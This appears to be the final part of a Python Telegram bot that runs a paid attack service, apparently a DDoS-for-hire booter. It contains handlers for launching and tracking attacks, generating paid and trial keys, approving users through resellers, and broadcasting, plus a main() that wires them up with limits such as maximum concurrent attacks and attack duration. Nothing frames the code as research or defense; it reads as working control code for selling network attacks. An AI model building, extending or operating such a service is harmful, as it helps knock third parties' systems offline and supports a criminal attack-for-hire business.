async def groups_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        groups = db.get_allowed_groups()
        
        if not groups:
            await update.message.reply_text("📭 No groups in allowed list.")
            return
        
        message = f"📋 Allowed Groups ({len(groups)})\n\n"
        for idx, group in enumerate(groups, 1):
            message += f"{idx}. Group ID: {group['group_id']}\n   Name: {group.get('group_name', 'N/A')}\n\n"
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Groups command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def blocked_ports_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    blocked_ports_str = get_blocked_ports_list()
    message = f"🚫 Blocked Ports\n\n{blocked_ports_str}\n\n📊 Total blocked: {len(BLOCKED_PORTS)} ports"
    await update.message.reply_text(message)

# ============= Approve User Command (for resellers) =============
@reseller_or_owner_required
async def approve_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 2:
            await update.message.reply_text("❌ Usage: /approveuser <user_id> <days>")
            return
        
        user_id = int(context.args[0])
        days = int(context.args[1])
        db = context.bot_data.get('db')
        
        if days <= 0 or days > 365:
            await update.message.reply_text("❌ Days must be between 1 and 365.")
            return
        
        if db.approve_user(user_id, days, update.effective_user.id, is_trial=False):
            expires_at = get_current_time() + timedelta(days=days)
            await update.message.reply_text(
                f"✅ User {user_id} has been approved for {days} days!\n"
                f"📅 Expires on: {expires_at.strftime('%Y-%m-%d %H:%M:%S')} UTC\n\n"
                f"Approved by: {update.effective_user.id}\n"
                f"⚠️ User can run {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!"
            )
            
            if db.is_reseller(update.effective_user.id):
                db.increment_reseller_approved(update.effective_user.id)
            
            try:
                await context.bot.send_message(
                    user_id,
                    f"✅ Congratulations! Your account has been approved for {days} days.\n"
                    f"📅 Expires on: {expires_at.strftime('%Y-%m-%d %H:%M:%S')} UTC\n\n"
                    f"⚠️ You can run up to {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n\n"
                    f"Use /help to see available commands."
                )
            except Exception as e:
                logger.error(f"Failed to notify user: {e}")
        else:
            await update.message.reply_text("❌ Failed to approve user.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID or days.")
    except Exception as e:
        logger.error(f"Approve reseller error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============= Main =============
async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Update {update} caused error {context.error}")
    if update and update.effective_message:
        await update.effective_message.reply_text("❌ An error occurred. Please try again later.")

async def attack_completion_monitor(application: Application):
    while True:
        await check_attack_completion(application)
        await asyncio.sleep(5)

async def background_cleanup_tasks(application: Application):
    while True:
        await check_expired_users_task(application)
        await asyncio.sleep(3600)

async def key_cleanup_tasks(application: Application):
    while True:
        await delete_expired_keys_task(application)
        await asyncio.sleep(3600)

def main():
    db_path = os.getenv("DB_PATH", "hosted_bot.db")
    db = HostedBotDB(db_path)
    
    application = Application.builder().token(BOT_TOKEN).build()
    application.bot_data['db'] = db
    
    # User commands
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("price", price_command))
    application.add_handler(CommandHandler("attack", attack_command))
    application.add_handler(CommandHandler("myattacks", myattacks_command))
    application.add_handler(CommandHandler("myinfo", myinfo_command))
    application.add_handler(CommandHandler("mystats", mystats_command))
    application.add_handler(CommandHandler("blockedports", blocked_ports_user_command))
    application.add_handler(CommandHandler("redeem", redeem_command))
    
    # Reseller commands
    application.add_handler(CommandHandler("genkey", genkey_command))
    application.add_handler(CommandHandler("trial", trial_command))
    application.add_handler(CommandHandler("trialstats", trialstats_command))
    application.add_handler(CommandHandler("keys", keys_command))
    application.add_handler(CommandHandler("approveuser", approve_reseller_command))
    
    # Owner commands
    application.add_handler(CommandHandler("addreseller", add_reseller_command))
    application.add_handler(CommandHandler("removereseller", remove_reseller_command))
    application.add_handler(CommandHandler("resellers", resellers_command))
    application.add_handler(CommandHandler("addpersonal", add_personal_user_command))
    application.add_handler(CommandHandler("removepersonal", remove_personal_user_command))
    application.add_handler(CommandHandler("personalusers", personal_users_command))
    application.add_handler(CommandHandler("addgroup", add_group_command))
    application.add_handler(CommandHandler("removegroup", remove_group_command))
    application.add_handler(CommandHandler("groups", groups_command))
    application.add_handler(CommandHandler("users", users_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("running", running_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("blockedports", blocked_ports_command))
    application.add_handler(CommandHandler("delkey", delkey_command))
    application.add_handler(CommandHandler("disapprove", disapprove_command))
    
    # Broadcast commands
    application.add_handler(CommandHandler("broadcast", broadcast_command))
    application.add_handler(CommandHandler("confirm_broadcast", confirm_broadcast_command))
    application.add_handler(CommandHandler("cancel_broadcast", cancel_broadcast_command))
    application.add_handler(CommandHandler("broadcast_test", broadcast_test_command))
    application.add_handler(CommandHandler("broadcast_status", broadcast_status_command))
    
    application.add_error_handler(error_handler)
    
    print("🤖 Hosted Bot is starting...")
    print(f"📁 Database: {db_path}")
    print(f"👑 Owner ID: {OWNER_ID}")
    print(f"🌐 API URL: {API_URL}")
    print(f"🎮 Max Concurrent Per User: {MAX_CONCURRENT_ATTACKS_PER_USER}")
    print(f"🌍 Max Total Concurrent: {MAX_TOTAL_CONCURRENT_ATTACKS}")
    print(f"⏱️ Max Attack Duration: {MAX_ATTACK_DURATION} seconds")
    print(f"🎟️ Trial Duration: {TRIAL_DURATION_HOURS} hours")
    print(f"🔐 Key System: ENABLED (Paid & Trial keys)")
    print(f"🔄 Auto User Revoke: ENABLED (checks every hour)")
    print(f"📢 Broadcast System: ENABLED")
    print(f"💰 Price Command: ENABLED")
    print("✅ Bot is running!")
    
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    loop.create_task(attack_completion_monitor(application))
    loop.create_task(background_cleanup_tasks(application))
    loop.create_task(key_cleanup_tasks(application))
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()